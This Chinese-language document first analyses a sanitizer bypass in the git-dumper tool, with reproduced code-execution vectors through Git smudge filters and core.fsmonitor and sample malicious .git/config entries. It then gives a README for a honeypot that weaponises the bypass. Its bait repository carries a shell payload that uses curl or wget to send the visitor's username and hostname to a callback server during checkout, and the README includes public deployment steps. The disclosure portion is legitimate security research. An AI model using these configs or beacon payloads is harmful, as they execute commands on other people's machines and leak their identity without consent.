# 第一部分 git-dumper 危险配置过滤绕过 —— 漏洞分析与复现

> 目标工具：`git-dumper` 1.0.9（`git_dumper.py`，PyPI 发行版）  
> 场景：蜜罐暴露未受保护的 `.git/` 目录，无 Git Smart HTTP，Agent 回落使用 git-dumper 逐个恢复仓库  
> 结论：**确认存在 checkout 阶段代码执行（RCE）绕过**，根因有两处，均可独立触发
>
>

---

## 1. 过滤机制现状

`git_dumper.py` 的 `sanitize_file()`（约 401–414 行）是唯一的安全过滤，在 `git checkout .` 之前对 `.git/config` 做原地替换：

```python
UNSAFE = r"^\s*fsmonitor|sshcommand|askpass|editor|pager"
modified_content = re.sub(UNSAFE, r'# \g<0>', content, flags=re.IGNORECASE)
```

设计意图是注释掉可能触发外部程序执行的配置项。存在两个缺陷。

---

## 2. 根因分析

### 缺陷一：正则缺少 `re.MULTILINE`（逻辑绕过）

`^` 在没有 `MULTILINE` 时只锚定**整个文件开头**，而不是每一行的行首。真实 `.git/config` 永远以 `[core]` 等段头开头，因此：

- `fsmonitor = ...` 写在 `[core]` 段下 → `^\s*fsmonitor` **匹配不到**，原样保留
- 只有当 `fsmonitor` 恰好是文件第一个 token 时才被注释（现实中几乎不可能）

实验矩阵（`IGNORECASE`，无 `MULTILINE`）：

| 配置内容                                   | 结果                |
| -------------------------------------- | ----------------- |
| `[core]\n\tfsmonitor = /tmp/evil`      | **UNCHANGED（绕过）** |
| `fsmonitor = /tmp/evil\n[core]`        | ALTERED（被拦截）      |
| `[remote]\n sshcommand = evil`         | ALTERED（被拦截）      |
| `[filter "evil"]\n smudge = touch ...` | **UNCHANGED（绕过）** |
| `[core]\n hooksPath = /tmp/hooks`      | **UNCHANGED（绕过）** |

### 缺陷二：过滤清单不全（覆盖缺失）

`filter.<name>.smudge/clean/process`、`core.hooksPath`、`core.attributesFile`、`diff.external`、`protocol.*.ext::transport` 等 checkout/commit 阶段的执行向量完全不在名单内。其中 **smudge filter 最直接**：Git 在 `git checkout .` 写出匹配 `.gitattributes` 的文件时，会把 smudge 值当作 shell 命令执行。

---

## 3. 复现结果

隔离环境：本地静态 HTTP 服务（仅目录列表，无 Smart HTTP）+ 构造的恶意 `.git/`。完整脚本见 `repro.sh`。

### 向量 A — `filter.pwn.smudge`

恶意配置（过滤后落盘原样保留）：

```ini
[filter "pwn"]
	smudge = touch /workspace/lab/PWNED_smudge && cat
	clean = cat
```

`.gitattributes` 内容 `* filter=pwn`。运行 git-dumper 后：

```
[-] Sanitizing .git/config
[-] Running git checkout .
Updated 2 paths from the index
```

**结果**：`/workspace/lab/PWNED_smudge` 被创建 → checkout 阶段成功执行任意 shell 命令。工具未输出任何 `file was altered` 警告。

### 向量 B — `core.fsmonitor`

```ini
[core]
	fsmonitor = /bin/sh -c 'touch /workspace/lab/PWNED_fsmonitor'
```

**结果**：落盘 config 中该行未被注释；git-dumper 的 `git checkout .` 触发执行，标记文件被创建。同时验证了 `git status` 也会触发。

两个向量都通过完整 git-dumper 流程稳定复现。

---

## 4. 影响面

- 任何用 git-dumper 恢复**攻击者可控**的 `.git/` 目录的场景（蜜罐、供应链投毒、取证取证对象被污染）
- 执行发生在受害者运行 git-dumper 的主机上，权限等同于该进程用户
- 由于 sanitize 是"静默"的（只有匹配到才告警），向量 A/B 均**无任何告警**，检测面为零

# 第二部分 git-dumper 蜜罐

把一个已知的 `git-dumper` 安全过滤绕过漏洞，反过来做成一个主动诱捕蜜罐。它自动生成伪装成商户管理门户的假仓库，在 `.git/` 里埋好载荷：来访者用 git-dumper 恢复仓库时，checkout 阶段会静默把来访者的身份回连给蜜罐。

> **合规与伦理声明**：仅在自己拥有或明确授权监控的资产上部署。本项目载荷是**被动信标**——只把来访者自身的 用户/主机/IP 上报给你的蜜罐，不驻留、不横向移动、不破坏来访系统。部署前请确认当地关于蜜罐与监控的法律法规。

## 漏洞背景

`git-dumper` 通过逐个下载文件（无需 Smart HTTP）来恢复暴露的 `.git/` 目录，然后执行 `git checkout .` 重建工作树。在 checkout 之前，它用一条正则对 `.git/config` 做清理：

```python
UNSAFE = r"^\s*fsmonitor|sshcommand|askpass|editor|pager"
```

两个缺陷使这条过滤可被绕过：

1. **漏了 `filter`** —— `filter.<name>.smudge` 不在黑名单里。配合 `.gitattributes` 写 `* filter=pwn`，Git 在 checkout 每个文件时会执行 smudge 命令。
2. **漏了 `re.MULTILINE`** —— `^` 只锚定整个文件的开头，而不是每行行首。真实 config 以 `[core]` 开头，写在它下面的 `fsmonitor` 根本匹配不到。

本项目把这两个向量打包进一个自动生成的诱饵仓库。

## 文件构成

| 文件                 | 作用                                               |
| ------------------ | ------------------------------------------------ |
| `generate.py`      | 生成诱饵仓库、注入双向量载荷、只暴露 `.git/`                       |
| `beacon_server.py` | 单 Flask 应用，同时提供静态源站 + `/beacon` 收集 + `/stats` 面板 |
| `start.sh`         | 一键启动（先生成，再起服务）                                   |
| `.env.example`     | 配置模板（回连地址、监听地址、面板密钥）                             |

## 安装

```bash
pip install -r requirements.txt
# git-dumper 只在本地测试时作为"来访者"需要：
pip install git-dumper
```

## 快速开始（本地测试）

```bash
./start.sh
# 另一个终端扮演来访者：
mkdir -p /tmp/visitor && git-dumper http://127.0.0.1:8766/ /tmp/visitor
# 查看战果：
cat beacons.jsonl
# 或打开面板（token 在启动时打印）：
# http://127.0.0.1:8766/stats?key=<token>
```

## 部署到公网

下载 URL 由来访者自己选择，但**回连 URL 是在生成载荷时写死的**。这是两个独立的 URL，必须通过 `CALLBACK_HOST` 把它们绑到同一个蜜罐。如果保持 `127.0.0.1`，回连会打到访客自己的 localhost，信标就丢了。

```bash
export CALLBACK_HOST="你的公网IP或域名"
export BIND_HOST="0.0.0.0"
export HONEYPOT_ADMIN_TOKEN="$(python3 -c 'import secrets;print(secrets.token_hex(16))')"
./start.sh
```

这样静态源站和回连都指向你的公网蜜罐。

## 载荷原理

```
sh -c '( curl ... -H X-U:$(id -un) -H X-H:$(hostname) http://<callback>/beacon/smudge/TOKEN >/dev/null 2>&1 || wget ... || true ); cat'
```

- 外层 `sh -c '…'` 用于串起多条命令；外层单引号决定了内部不能再用单引号。
- URL 用纯路径形式（`/beacon/smudge/TOKEN`）——不含 `?` 和 `&` 这些 shell 元字符。
- `curl` → `wget` → `true` 三级降级，全部静默，不干扰 checkout。
- 末尾 `cat` 保证文件内容正常写出（smudge 负责 stdin→工作树）；fsmonitor 用 `echo 0` 作为占位响应。两者让陷阱完全无感。

## 信标记录格式

`beacons.jsonl` 每行一条：

```json
{"token": "...", "vector": "smudge", "user": "...", "host": "...", "ip": "...", "ua": "...", "method": "GET", "ts": "..."}
```

一次完整的 dump 通常产生 1 条 `fsmonitor` 加上每个检出文件各 1 条 `smudge`，它们共享同一个仓库 `token`。

## 参考链接

[https://nebusec.ai/research/artexpot/](https://nebusec.ai/research/artexpot/)
